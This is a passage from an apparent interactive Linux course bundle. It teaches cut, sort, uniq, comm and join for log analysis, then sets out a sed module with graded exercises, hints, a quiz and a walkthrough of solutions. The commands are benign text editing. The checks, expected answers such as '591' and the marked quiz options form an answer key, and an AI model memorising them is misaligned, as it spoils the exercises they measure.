<p>Each of these programs does one small thing. The pipe <code>|</code> hands the output of one to the next. You build such a chain step by step: write the first part, look at the result, then add the next one.</p>
<h2 id="s-cut-out-columns">Cut out columns</h2>
<pre><code>192.0.2.83 - paige [18/Nov/2026:09:09:02 +0000] &quot;GET /track HTTP/1.1&quot; 200 6188 &quot;-&quot; &quot;Mozilla/5.0 ...&quot;
1          2 3     4                     5       6    7      8         9   10   11  12
</code></pre>
<p><code>cut</code> splits each line at one character and prints the fields that you ask for:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Prints</th>
</tr>
</thead>
<tbody><tr>
<td><code>cut -d&#39; &#39; -f1</code></td>
<td>Field 1, split at spaces</td>
</tr>
<tr>
<td><code>cut -d&#39; &#39; -f1,9</code></td>
<td>Fields 1 and 9</td>
</tr>
<tr>
<td><code>cut -d: -f2-4</code></td>
<td>Fields 2 to 4, split at colons</td>
</tr>
<tr>
<td><code>cut -f2</code></td>
<td>Field 2, split at tabs. This is the default</td>
</tr>
<tr>
<td><code>cut -c1-15</code></td>
<td>The first 15 characters</td>
</tr>
</tbody></table></div>
<p>You may choose the character freely. If you split the line above at <code>&quot;</code>, field 2 is the request, and field 6 is the program of the visitor, although it has spaces inside.</p>
<p>Two spaces in a row have an empty field between them. <code>tr -s &#39; &#39;</code> squeezes them into one first.</p>
<h2 id="s-the-top-list">The top list</h2>
<pre><code>cut -d&#39; &#39; -f1 access.log | sort | uniq -c | sort -rn | head
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cut</code></td>
<td>Take the column that you want to count</td>
</tr>
<tr>
<td><code>sort</code></td>
<td>Put equal lines next to each other</td>
</tr>
<tr>
<td><code>uniq -c</code></td>
<td>Collapse them, with the number in front</td>
</tr>
<tr>
<td><code>sort -rn</code></td>
<td>Biggest number first</td>
</tr>
<tr>
<td><code>head</code></td>
<td>Only the top ten</td>
</tr>
</tbody></table></div>
<p>This is the most useful line of this whole module. It answers &quot;who is the loudest?&quot; for addresses, users, paths, error messages, anything.</p>
<p><code>uniq</code> sees only neighbours. Without the first <code>sort</code>, it is wrong. More options:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>uniq -c</code></td>
<td>Each line once, with its number</td>
</tr>
<tr>
<td><code>uniq -d</code></td>
<td>Only lines that appear more than once</td>
</tr>
<tr>
<td><code>uniq -u</code></td>
<td>Only lines that appear exactly once</td>
</tr>
<tr>
<td><code>sort -u</code></td>
<td>Each line once. Short for <code>sort | uniq</code></td>
</tr>
</tbody></table></div>
<h2 id="s-sort-the-right-way">Sort the right way</h2>
<p>Without options, <code>sort</code> compares characters, not values: 10 comes before 9.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Compares</th>
</tr>
</thead>
<tbody><tr>
<td><code>-n</code></td>
<td>Numbers</td>
</tr>
<tr>
<td><code>-h</code></td>
<td>Sizes such as 20K, 88M, 1.2G</td>
</tr>
<tr>
<td><code>-V</code></td>
<td>Texts with numbers inside, such as versions and IP addresses</td>
</tr>
<tr>
<td><code>-M</code></td>
<td>Names of months</td>
</tr>
<tr>
<td><code>-r</code></td>
<td>Turn the order around</td>
</tr>
</tbody></table></div>
<p>To sort by a column, use <code>-k</code> for key and <code>-t</code> for the separator:</p>
<pre><code>sort -k10,10n access.log         by column 10, as a number
sort -t, -k2,2 badges.csv        by column 2, split at commas
sort -k1,1 -k3,3nr file          by column 1, then by column 3, biggest first
</code></pre>
<p><code>-k10,10</code> means &quot;from field 10 to field 10&quot;. If you write only <code>-k10</code>, the key goes on to the end of the line. Without <code>-t</code>, sort takes any number of spaces as one separator.</p>
<p>The order also depends on the <strong>language settings</strong>. In English, upper and lower case and punctuation count little. <code>LC_ALL=C sort</code> compares plain bytes. It is faster, and the same everywhere. If two tools disagree about the order, this is the reason.</p>
<h2 id="s-change-characters">Change characters</h2>
<p><code>tr</code> replaces or deletes single characters. It reads only from standard input.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>tr A-Z a-z</code></td>
<td>To lower case</td>
</tr>
<tr>
<td><code>tr -d &#39;\\r&#39;</code></td>
<td>Delete all carriage returns</td>
</tr>
<tr>
<td><code>tr -s &#39; &#39;</code></td>
<td>Several spaces become one</td>
</tr>
<tr>
<td><code>tr &#39;,&#39; &#39;\\n&#39;</code></td>
<td>One entry per line</td>
</tr>
</tbody></table></div>
<p>Clean first, then count. Otherwise Mary, MARY and mary are three people.</p>
<p><code>paste -sd,</code> does the opposite of the last line: it joins all lines into one, with commas.</p>
<h2 id="s-compare-two-lists">Compare two lists</h2>
<p><code>comm</code> compares two <strong>sorted</strong> files and prints three columns:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Column</th>
<th>Holds</th>
<th>Hide it with</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td>Only in the first file</td>
<td><code>-1</code></td>
</tr>
<tr>
<td>2</td>
<td>Only in the second file</td>
<td><code>-2</code></td>
</tr>
<tr>
<td>3</td>
<td>In both</td>
<td><code>-3</code></td>
</tr>
</tbody></table></div>
<p>So <code>comm -13 monday tuesday</code> shows what is new on Tuesday, and <code>comm -12</code> what both have. If the files are not sorted, comm complains. Bash can sort them on the way, without extra files:</p>
<pre><code>comm -13 &lt;(sort seen-monday.txt) &lt;(sort seen-tuesday.txt)
</code></pre>
<p><code>&lt;( ... )</code> runs a command and gives its output to the other program as if it was a file. A list of what is normal, compared with what is there today, is one of the best alarms.</p>
<h2 id="s-join-two-lists">Join two lists</h2>
<p><code>join</code> puts together lines of two files that have the same value in one column, for example a number in one file and the name in the other one.</p>
<pre><code>join -t, -1 1 -2 2 people.sorted badges.sorted
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>-t,</code></td>
<td>Split at commas</td>
</tr>
<tr>
<td><code>-1 1</code></td>
<td>In the first file, compare field 1</td>
</tr>
<tr>
<td><code>-2 2</code></td>
<td>In the second file, compare field 2</td>
</tr>
<tr>
<td><code>-a 1</code></td>
<td>Also print lines of file 1 without a partner</td>
</tr>
<tr>
<td><code>-v 2</code></td>
<td>Print <strong>only</strong> the lines of file 2 without a partner</td>
</tr>
</tbody></table></div>
<p>Both files must be sorted by the column that you compare. If not, join says <code>is not sorted</code>, and the result has holes.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/coreutils/manual/html_node/Operating-on-sorted-files.html" target="_blank" rel="noopener noreferrer">GNU coreutils: operating on sorted files</a></li>
<li><a href="https://www.gnu.org/software/coreutils/manual/html_node/sort-invocation.html" target="_blank" rel="noopener noreferrer">GNU coreutils: sort</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"06-sed",title:"sed, the editor without hands",summary:"Change text while it flows past. Repair configurations, turn dates around, and cut a crash out of a log, without opening a single file.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["linux","sed","regex","configuration"],objectives:["Replace text and patterns","Change files safely with a copy","Limit a change to certain lines","Rearrange a line with groups"],standards:{nist:["SP 800-92"],cwe:["CWE-489"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["edits"],apps:["terminal","editor","files","tester","guide"],open:["terminal"],banner:!1,notify:{title:"From: ops",body:"A few files on app01 need small changes, and there are 200 more servers like it. So please no editor. Show me how to do it with one command each.",icon:"report"}},checks:[{id:"show",title:"Print `booking.conf` with `port = 3100` instead of `port = 3000`. Do not change the file yet",type:"simulated_state",condition:"said(/^sed /, /port = 3100/)",see:{t:"A stream",id:"s-a-stream"},near:[{k:"cmd",re:"^sed -i",fl:"",html:"That already changes the file. Here, look at the result first, without <code>-i</code>."},{k:"cmd",re:"^sed s\\/3000\\/3100 ",fl:"",html:"The last slash is missing: <code>s/old/new/</code>."}],hints:["<code>s</code> for substitute, then the old text and the new text, separated by slashes.","Put the command in single quotes, and the name of the file behind it.","<code>sed &#39;s/3000/3100/&#39; booking.conf</code>"],learnHtml:"sed reads the file, changes the text on the way, and prints it. The file stays as it is. That is your safety net: look first, change later. The first match in each line is enough here.",answer:{cmds:["sed 's/3000/3100/' booking.conf"]},titleHtml:"Print <code>booking.conf</code> with <code>port = 3100</code> instead of <code>port = 3000</code>. Do not change the file yet"},{id:"keep",title:"Now change it in the file itself, and let sed keep the old version as `booking.conf.bak`",type:"simulated_state",condition:"has(/home/learner/booking.conf, /^port = 3100$/m) && has(/home/learner/booking.conf.bak, /^port = 3000$/m)",see:{t:"Change the file",id:"s-change-the-file"},near:[{k:"if",cond:"has(/home/learner/booking.conf, /port = 3100/) && gone(/home/learner/booking.conf.bak)",html:"The change is right, but there is no copy. Change it back with <code>sed -i &#39;s/3100/3000/&#39; booking.conf</code>, and use <code>-i.bak</code>."},{k:"if",cond:"has(/home/learner/booking.conf.bak, /port = 3100/)",html:"The copy has the new port too, because you ran it twice. Bring the old one back: <code>sed -i &#39;s/3100/3000/&#39; booking.conf</code>, then once more with <code>-i.bak</code>."},{k:"cmd",re:"^sed -i \\.bak",fl:"",html:"No space between <code>-i</code> and <code>.bak</code>."},{k:"cmd",re:"^sed .*booking\\.conf ?> ?booking\\.conf",fl:"",html:"The shell empties the file before sed reads it. Bring it back from the desktop with Reset, or write it again."}],hints:["<code>-i</code> changes the file. Which ending should the copy have?","The ending stands directly behind <code>-i</code>, without a space.","<code>sed -i.bak &#39;s/3000/3100/&#39; booking.conf</code>. Then compare: <code>diff booking.conf.bak booking.conf</code>."],learnHtml:"Now it is right, so change the file. With an ending directly behind <code>-i</code>, sed keeps the old version. On a server, this copy has saved many evenings.",answer:{cmds:["sed -i.bak 's/3000/3100/' booking.conf"]},titleHtml:"Now change it in the file itself, and let sed keep the old version as <code>booking.conf.bak</code>"},{id:"slash",title:"`shares.txt` has Windows paths. Write a version with `/` instead of every `\\` to `~/shares-unix.txt`",type:"simulated_state",condition:"has(/home/learner/shares-unix.txt, /^files01\\/public\\/forms\\/visitor\\.pdf\\nfiles01\\/public\\/maps\\/yard-north\\.png\\nfiles01\\/ops\\/backup\\/2026\\/november\\.zip\\n$/)",see:{t:"A stream",id:"s-a-stream"},near:[{k:"if",cond:"has(/home/learner/shares-unix.txt, /files01\\/public\\\\/)",html:"Only the first one in each line has changed. Add <code>g</code> at the end."},{k:"cmd",re:"^sed 's.\\\\.\\/.g?' shares",fl:"",html:"One backslash takes away the power of the next character. Write two."}],hints:["The old text is <code>\\\\</code>. If you use slashes as separators, the new slash also needs a backslash: <code>\\/</code>.","With another separator, it is easier to read: <code>s|\\\\|/|g</code>.","<code>sed &#39;s|\\\\|/|g&#39; shares.txt &gt; ~/shares-unix.txt</code>"],learnHtml:"Two things meet here. A backslash has a special meaning, so you have to write it twice. And there are several in each line, so you need <code>g</code> to replace all of them, not only the first.",answer:{cmds:["sed 's|\\\\|/|g' shares.txt > ~/shares-unix.txt"]},titleHtml:"<code>shares.txt</code> has Windows paths. Write a version with <code>/</code> instead of every <code>\\</code> to <code>~/shares-unix.txt</code>"},{id:"path",title:"The website has moved. In `site.conf`, change every `/srv/old/www` to `/srv/www`",type:"simulated_state",condition:"has(/home/learner/site.conf, /root \\/srv\\/www;[\\s\\S]*alias \\/srv\\/www\\/static\\/[\\s\\S]*alias \\/srv\\/www\\/docs\\//) && !has(/home/learner/site.conf, /old/)",see:{t:"A stream",id:"s-a-stream"},near:[{k:"cmd",re:"^sed (?!.*-i).*srv\\/old",fl:"",html:"Right, but only on the screen. Add <code>-i</code>."},{k:"cmd",re:"^sed (-i\\S* )?'s\\/\\/srv",fl:"",html:"sed takes the second slash as the end of the pattern. Use another separator: <code>s|old|new|</code>."}],hints:["The character behind <code>s</code> becomes the separator.","<code>s|/srv/old/www|/srv/www|g</code>","<code>sed -i &#39;s|/srv/old/www|/srv/www|g&#39; site.conf</code>"],learnHtml:"Paths are full of slashes. With <code>|</code> or <code>#</code> as separator, the command stays readable, and you do not lose count of the backslashes. The old path appears in three lines.",answer:{cmds:["sed -i 's|/srv/old/www|/srv/www|g' site.conf"]},titleHtml:"The website has moved. In <code>site.conf</code>, change every <code>/srv/old/www</code> to <code>/srv/www</code>"},{id:"debug",title:"Switch off `debug = on` in `booking.conf`: put a `#` in front of the line, and leave the rest as it is",type:"simulated_state",condition:"has(/home/learner/booking.conf, /^#\\s?debug = on$/m) && !has(/home/learner/booking.conf, /^debug/m)",see:{t:"Reuse what you found",id:"s-reuse-what-you-found"},near:[{k:"if",cond:"!has(/home/learner/booking.conf, /debug/)",html:"The line is gone. It should stay, with a <code>#</code> in front. Copy it back from <code>booking.conf.bak</code>."},{k:"cmd",re:"s\\/\\^?debug\\/#\\/",fl:"",html:"Now only the <code>#</code> is left of the word. Use <code>#&amp;</code> as the new text."}],hints:["Find <code>debug</code> at the start of the line. The new text is a <code>#</code> and then the same again.","The same again is <code>&amp;</code>.","<code>sed -i &#39;s/^debug/#&amp;/&#39; booking.conf</code>"],learnHtml:"Debug messages can show more than they should, so this has to be off in production. <code>&amp;</code> stands for everything that the pattern has matched. So you do not have to repeat the text.",answer:{cmds:["sed -i 's/^debug/#&/' booking.conf"]},titleHtml:"Switch off <code>debug = on</code> in <code>booking.conf</code>: put a <code>#</code> in front of the line, and leave the rest as it is"},{id:"section",title:"Only the port of the **database** changes to 5433. The two other ports stay",type:"simulated_state",condition:"has(/home/learner/booking.conf, /\\[database\\][^[]*\\nport = 5433\\n/) && has(/home/learner/booking.conf, /\\[server\\][^[]*\\nport = 3100\\n/) && has(/home/learner/booking.conf, /\\[mail\\][^[]*\\nport = 25\\n/)",see:{t:"Which lines",id:"s-which-lines"},near:[{k:"if",cond:"has(/home/learner/booking.conf, /\\[server\\][^[]*port = 5433/)",html:"All ports have changed. Bring back the others: 3100 for the server and 25 for mail. Then limit the command to the range."},{k:"if",cond:"has(/home/learner/booking.conf, /\\[mail\\][^[]*port = 5433/)",html:"The port for mail has changed as well. Set it back to 25, and use the range from <code>[database]</code> to <code>[mail]</code>."},{k:"cmd",re:"\\/\\[database\\]\\/",fl:"",html:"Without a backslash, <code>[database]</code> is one letter out of this list. Write <code>\\[database\\]</code>."}],hints:["A range is written <code>/start/,/end/</code>, directly before the <code>s</code>.","The start is <code>/^\\[database\\]/</code> and the end is <code>/^\\[mail\\]/</code>.","<code>sed -i &#39;/^\\[database\\]/,/^\\[mail\\]/s/^port = .*/port = 5433/&#39; booking.conf</code>"],learnHtml:"There are three ports in this file. A range limits the change to one section: from the line <code>[database]</code> to the line <code>[mail]</code>. Square brackets are special in patterns, so they need a backslash.",answer:{cmds:["sed -i '/^\\[database\\]/,/^\\[mail\\]/s/^port = .*/port = 5433/' booking.conf"]},titleHtml:"Only the port of the <strong>database</strong> changes to 5433. The two other ports stay"},{id:"append",title:"Add the line `max_upload = 20M` directly below `[server]`",type:"simulated_state",condition:"has(/home/learner/booking.conf, /^\\[server\\]\\nmax_upload = 20M\\n/m)",see:{t:"Delete, print, add",id:"s-delete-print-add"},near:[{k:"if",cond:"has(/home/learner/booking.conf, /max_upload = 20M\\n\\[server\\]/)",html:"That is one line too high. <code>i</code> inserts before, <code>a</code> appends after."},{k:"if",cond:"has(/home/learner/booking.conf, /max_upload = 20M[\\s\\S]*max_upload = 20M/)",html:"The line is there more than once. Delete them with <code>sed -i &#39;/max_upload/d&#39; booking.conf</code>, and add it again once."}],hints:["Which line should it follow? Use it as the address, and then the command <code>a</code>.","<code>/^\\[server\\]/a max_upload = 20M</code>","<code>sed -i &#39;/^\\[server\\]/a max_upload = 20M&#39; booking.conf</code>"],learnHtml:"<code>a</code> appends a line behind each line that matches. This is how scripts add a setting to the right section without anybody opening the file. <code>i</code> would put it before.",answer:{cmds:["sed -i '/^\\[server\\]/a max_upload = 20M' booking.conf"]},titleHtml:"Add the line <code>max_upload = 20M</code> directly below <code>[server]</code>"},{id:"clean",title:"Write `booking.conf` without comments and empty lines to `~/clean.conf`",type:"simulated_state",condition:"has(/home/learner/clean.conf, /^\\[server\\]\\n/) && has(/home/learner/clean.conf, /port = 25\\n?$/) && !has(/home/learner/clean.conf, /^\\s*(#|\\n)/m)",see:{t:"Delete, print, add",id:"s-delete-print-add"},near:[{k:"if",cond:"exists(/home/learner/clean.conf) && has(/home/learner/clean.conf, /^#/m)",html:"There is still a comment in it. Add <code>/^#/d</code>."},{k:"if",cond:"exists(/home/learner/clean.conf) && has(/home/learner/clean.conf, /\\n\\n/)",html:"There are still empty lines. Add <code>/^$/d</code>."},{k:"cmd",re:"^sed -i .*\\/d",fl:"",html:"That deletes the comments in the original. Write to a new file instead."}],hints:["One command for lines that begin with <code>#</code>, one for empty lines.","<code>/^#/d</code> and <code>/^$/d</code>","<code>sed &#39;/^#/d;/^$/d&#39; booking.conf &gt; ~/clean.conf</code>"],learnHtml:"Without comments and empty lines, you see what really counts. <code>d</code> deletes every line that matches. Two commands can stand in one line, separated by <code>;</code>.",answer:{cmds:["sed '/^#/d;/^$/d' booking.conf > ~/clean.conf"]},titleHtml:"Write <code>booking.conf</code> without comments and empty lines to <code>~/clean.conf</code>"},{id:"names",title:"Turn the names in `staff.txt` around, `Bright, Lily` instead of `Lily Bright`, and write them to `~/staff-list.txt`",type:"simulated_state",condition:"has(/home/learner/staff-list.txt, /^Bright, Lily\\nOakley, Mary\\nRiley, Paige\\nOlson, Martin\\nHale, Tom\\nClark, Iris\\n$/)",see:{t:"Reuse what you found",id:"s-reuse-what-you-found"},near:[{k:"cmd",re:"^sed (?!.*-\\w*[Er]).*\\(\\.\\+\\)",fl:"",html:"Without <code>-E</code>, the brackets are normal characters. Add <code>-E</code>."},{k:"if",cond:"has(/home/learner/staff-list.txt, /^Bright Lily/)",html:"The comma is missing between the names."}],hints:["One group for the first name, a space, and one group for the last name.","<code>(.+) (.+)</code> is the pattern. The new text is <code>\\2, \\1</code>.","<code>sed -E &#39;s/(.+) (.+)/\\2, \\1/&#39; staff.txt &gt; ~/staff-list.txt</code>"],learnHtml:"Two groups remember the two parts of the name. In the new text, you call them by number, in any order and with anything between them. <code>-E</code> saves you the backslashes before the brackets.",answer:{cmds:["sed -E 's/(.+) (.+)/\\2, \\1/' staff.txt > ~/staff-list.txt"]},titleHtml:"Turn the names in <code>staff.txt</code> around, <code>Bright, Lily</code> instead of <code>Lily Bright</code>, and write them to <code>~/staff-list.txt</code>"},{id:"dates",title:"The dates in `visits.txt` cannot be sorted. Write them as `2026-11-16` to `~/visits-iso.txt`. The rest of each line stays",type:"simulated_state",condition:"has(/home/learner/visits-iso.txt, /^2026-11-16 berth 4, tide 05\\/40\\n2026-11-17 gate 2, visitor 3\\n2026-11-17 berth 1, crane check\\n2026-11-18 office, 2 visitors\\n$/)",see:{t:"Reuse what you found",id:"s-reuse-what-you-found"},near:[{k:"if",cond:"has(/home/learner/visits-iso.txt, /05-40/)",html:"The tide 05/40 has changed too. Do not replace every slash. Describe the date with three groups."},{k:"if",cond:"has(/home/learner/visits-iso.txt, /2026-16-11/)",html:"Day and month are the wrong way round. The order is year, month, day: <code>\\3-\\2-\\1</code>."}],hints:["Three groups: two digits, two digits, four digits. Use <code>#</code> as the separator.","<code>^([0-9]{2})/([0-9]{2})/([0-9]{4})</code> finds the date. In which order do you want the groups?","<code>sed -E &#39;s#^([0-9]{2})/([0-9]{2})/([0-9]{4})#\\3-\\2-\\1#&#39; visits.txt &gt; ~/visits-iso.txt</code>"],learnHtml:"If the year comes first, then the month, then the day, a plain sort puts the dates in order. Look at the first line too: <code>05/40</code> also has a slash and must not change. So describe the date exactly, and pin it to the start of the line.",answer:{cmds:["sed -E 's#^([0-9]{2})/([0-9]{2})/([0-9]{4})#\\3-\\2-\\1#' visits.txt > ~/visits-iso.txt"]},titleHtml:"The dates in <code>visits.txt</code> cannot be sorted. Write them as <code>2026-11-16</code> to <code>~/visits-iso.txt</code>. The rest of each line stays"},{id:"range",title:"Cut the crash out of `booking.log`: from the first line with `06:10:02` to the line with `06:25:31`. Save it as `~/crash.log`",type:"simulated_state",condition:"lines(/home/learner/crash.log, 71) && has(/home/learner/crash.log, /^2026-11-18 06:10:02 ERROR no free[\\s\\S]*06:25:31 INFO  all workers are back\\n$/)",see:{t:"Delete, print, add",id:"s-delete-print-add"},near:[{k:"cmd",re:"^sed '\\/06:10:02.*p'",fl:"",html:"Without <code>-n</code>, sed prints every line, and these lines twice."},{k:"if",cond:"exists(/home/learner/crash.log) && !lines(/home/learner/crash.log, 71)",html:"The file should have 71 lines, from the first 06:10:02 to 06:25:31."}],hints:["A range has a start and an end, both written as patterns.","<code>sed -n &#39;/06:10:02/,/06:25:31/p&#39; booking.log</code>","<code>sed -n &#39;/06:10:02/,/06:25:31/p&#39; booking.log &gt; ~/crash.log</code>"],learnHtml:"For a report, you want only the lines of the incident. <code>-n</code> switches off the normal output, and <code>p</code> prints the range. The first and the last line belong to it.",answer:{cmds:["sed -n '/06:10:02/,/06:25:31/p' booking.log > ~/crash.log"]},titleHtml:"Cut the crash out of <code>booking.log</code>: from the first line with <code>06:10:02</code> to the line with <code>06:25:31</code>. Save it as <code>~/crash.log</code>"},{id:"count",title:"In `booking.log`, the stack trace is spread over several lines that begin with spaces. Join them to the line before. How many lines are left?",detail:"The lesson has the recipe.",type:"answer_submitted",prompt:"Number of lines",accept:["591"],see:{t:"Join lines",id:"s-join-lines"},near:[{k:"ans",v:"594",html:"These are all lines, as they stand in the file. Join the lines of the stack trace first."},{k:"cmd",re:"^sed '\\/\\^    at",fl:"",html:"You could delete these lines, but then the information is gone. Join them."}],hints:["Take the recipe from the lesson, and send the result to <code>wc -l</code>.","<code>sed -e &#39;:a&#39; -e &#39;$!N;s/\\n    at / &lt; at /;ta&#39; -e &#39;P;D&#39; booking.log | grep FATAL</code> shows the joined line.","The same with <code>| wc -l</code> instead of grep prints <strong>591</strong>."],learnHtml:"One event, one line: only then can you count and sort. The recipe in the lesson adds the next line, looks whether it belongs to the one before, and glues them together. Try to follow what each part does.",answer:{v:"591"},titleHtml:"In <code>booking.log</code>, the stack trace is spread over several lines that begin with spaces. Join them to the line before. How many lines are left?",detailHtml:"The lesson has the recipe."}],flags:[],quiz:[{id:"q1",prompt:"`sed 's/a/b/' file` runs without an error, but the file is the same as before. Why?",options:["sed needs sudo to change any file","The file is protected","sed prints the result, and leaves the file alone","The g is missing, so nothing was replaced"],correct:2,explanation:"That is good for you: look at the result first, and add `-i` when it is right.",promptHtml:"<code>sed &#39;s/a/b/&#39; file</code> runs without an error, but the file is the same as before. Why?",optionsHtml:["sed needs sudo to change any file","The file is protected","sed prints the result, and leaves the file alone","The g is missing, so nothing was replaced"],explHtml:"That is good for you: look at the result first, and add <code>-i</code> when it is right."},{id:"q2",prompt:"What is the g for in `s/old/new/g`?",options:["It replaces every match in the line","It works on all files in the folder","It ignores upper and lower case in the old text","It asks you before each change, like a guard"],correct:0,explanation:"Without g, only the first match of each line changes. `I` ignores upper and lower case.",promptHtml:"What is the g for in <code>s/old/new/g</code>?",optionsHtml:["It replaces every match in the line","It works on all files in the folder","It ignores upper and lower case in the old text","It asks you before each change, like a guard"],explHtml:"Without g, only the first match of each line changes. <code>I</code> ignores upper and lower case."},{id:"q3",prompt:"You want to replace `/etc/old` with `/etc/new`. Which form is the easiest to read?",options:["`s|/etc/old|/etc/new|`","`s//etc/old//etc/new/`","`s/\\/etc\\/old/\\/etc\\/new/`","It is not possible"],correct:0,explanation:"The character behind `s` is the separator. Choose one that does not appear in the text.",promptHtml:"You want to replace <code>/etc/old</code> with <code>/etc/new</code>. Which form is the easiest to read?",optionsHtml:["<code>s|/etc/old|/etc/new|</code>","<code>s//etc/old//etc/new/</code>","<code>s/\\/etc\\/old/\\/etc\\/new/</code>","It is not possible"],explHtml:"The character behind <code>s</code> is the separator. Choose one that does not appear in the text."},{id:"q4",prompt:"What does `sed -n '10,20p' app.log` do?",options:["It prints 10 columns","It deletes lines 10 to 20","It prints lines 10 to 20 twice","It prints only lines 10 to 20"],correct:3,explanation:"`-n` switches off the normal output, `p` prints. Without `-n`, these lines would appear twice.",promptHtml:"What does <code>sed -n &#39;10,20p&#39; app.log</code> do?",optionsHtml:["It prints 10 columns","It deletes lines 10 to 20","It prints lines 10 to 20 twice","It prints only lines 10 to 20"],explHtml:"<code>-n</code> switches off the normal output, <code>p</code> prints. Without <code>-n</code>, these lines would appear twice."},{id:"q5",prompt:"In the new text of `s/.../.../`, `&` means",options:["The word and","The whole text that was matched","Run this command in the background, as in the shell","The first group of the pattern, like `\\1`"],correct:1,explanation:"So `s/^debug/#&/` puts a `#` in front. For groups, use `\\1`, `\\2` and so on.",promptHtml:"In the new text of <code>s/.../.../</code>, <code>&amp;</code> means",optionsHtml:["The word and","The whole text that was matched","Run this command in the background, as in the shell","The first group of the pattern, like <code>\\1</code>"],explHtml:"So <code>s/^debug/#&amp;/</code> puts a <code>#</code> in front. For groups, use <code>\\1</code>, <code>\\2</code> and so on."}],groups:[{title:"Replace",checks:["show","keep","slash","path"]},{title:"Only certain lines",checks:["debug","section","append","clean"]},{title:"Rearrange",checks:["names","dates","range","count"]}],walk:`<ol>
<li><code>sed &#39;s/3000/3100/&#39; booking.conf</code></li>
<li><code>sed -i.bak &#39;s/3000/3100/&#39; booking.conf</code></li>
<li><code>sed &#39;s/\\\\/\\//g&#39; shares.txt &gt; ~/shares-unix.txt</code></li>
<li><code>sed -i &#39;s|/srv/old/www|/srv/www|g&#39; site.conf</code></li>
<li><code>sed -i &#39;s/^debug/#&amp;/&#39; booking.conf</code></li>
<li><code>sed -i &#39;/^\\[database\\]/,/^\\[mail\\]/s/^port = .*/port = 5433/&#39; booking.conf</code></li>
<li><code>sed -i &#39;/^\\[server\\]/a max_upload = 20M&#39; booking.conf</code></li>
<li><code>sed &#39;/^#/d;/^$/d&#39; booking.conf &gt; ~/clean.conf</code></li>
<li><code>sed -E &#39;s/(.+) (.+)/\\2, \\1/&#39; staff.txt &gt; ~/staff-list.txt</code></li>
<li><code>sed -E &#39;s#^([0-9]{2})/([0-9]{2})/([0-9]{4})#\\3-\\2-\\1#&#39; visits.txt &gt; ~/visits-iso.txt</code></li>
<li><code>sed -n &#39;/06:10:02/,/06:25:31/p&#39; booking.log &gt; ~/crash.log</code></li>
<li>The recipe above, with <code>| wc -l</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to replace text in many lines, or in many files</li>
<li>How to change a file safely</li>
<li>How to touch only the lines that you mean</li>
<li>How to put the parts of a line into another order</li>
</ul>
<h2 id="s-a-stream">A stream</h2>
<p>sed means <strong>stream editor</strong>. It reads a text line by line, applies your commands to each line, and prints the result. The file itself does not change, unless you ask for it. So you can always look first.</p>
<pre><code>sed &#39;s/3000/3100/&#39; booking.conf
</code></pre>
<p><code>s</code> stands for substitute, which means replace: first the old text, then the new one. The old text is a regular expression. Always write the whole command in single quotes.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Form</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>s/old/new/</code></td>
<td>Replace the first match in each line</td>
</tr>
<tr>
<td><code>s/old/new/g</code></td>
<td>Replace every match (g for global)</td>
</tr>
<tr>
<td><code>s/old/new/2</code></td>
<td>Replace only the second match</td>
</tr>
<tr>
<td><code>s/old/new/I</code></td>
<td>Ignore upper and lower case</td>
</tr>
<tr>
<td><code>s|/srv/a|/srv/b|</code></td>
<td>Another separator. Good for paths</td>
</tr>
<tr>
<td><code>y/abc/xyz/</code></td>
<td>Replace single characters, like <code>tr</code></td>
</tr>
</tbody></table></div>
<p>The character behind <code>s</code> is the <strong>separator</strong>. A slash is only a habit. If your text has slashes, use <code>|</code> or <code>#</code>. To find a backslash, write <code>\\\\</code>.</p>
<h2 id="s-change-the-file">Change the file</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>-i</code></td>
<td>Change the file itself (in place)</td>
</tr>
<tr>
<td><code>-i.bak</code></td>
<td>The same, but keep the old version with the ending <code>.bak</code></td>
</tr>
<tr>
<td><code>-n</code></td>
<td>Print nothing by itself</td>
</tr>
<tr>
<td><code>-E</code></td>
<td>Extended patterns, as in <code>grep -E</code></td>
</tr>
<tr>
<td><code>-e</code></td>
<td>One more command. You can also separate them with <code>;</code></td>
</tr>
</tbody></table></div>
<p>Work in this order: first without <code>-i</code>, and read the result. Then with <code>-i.bak</code>. Then compare with <code>diff file.bak file</code>. A small mistake with <code>-i</code> on 200 servers is a big one.</p>
<p>Never write <code>sed ... file &gt; file</code>. The shell empties the file before sed can read it.</p>
<p>On a Mac, <code>sed -i</code> needs an extra word: <code>sed -i &#39;&#39; ...</code>. That is another version of sed.</p>
<h2 id="s-which-lines">Which lines</h2>
<p>In front of a command, you can say for which lines it counts. This is called an <strong>address</strong>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Address</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>5</code></td>
<td>Line 5</td>
</tr>
<tr>
<td><code>$</code></td>
<td>The last line</td>
</tr>
<tr>
<td><code>10,20</code></td>
<td>Lines 10 to 20</td>
</tr>
<tr>
<td><code>/ERROR/</code></td>
<td>Lines with a match</td>
</tr>
<tr>
<td><code>/start/,/end/</code></td>
<td>From the first match to the second one, both included</td>
</tr>
<tr>
<td><code>/ERROR/!</code></td>
<td>All lines <strong>without</strong> a match</td>
</tr>
</tbody></table></div>
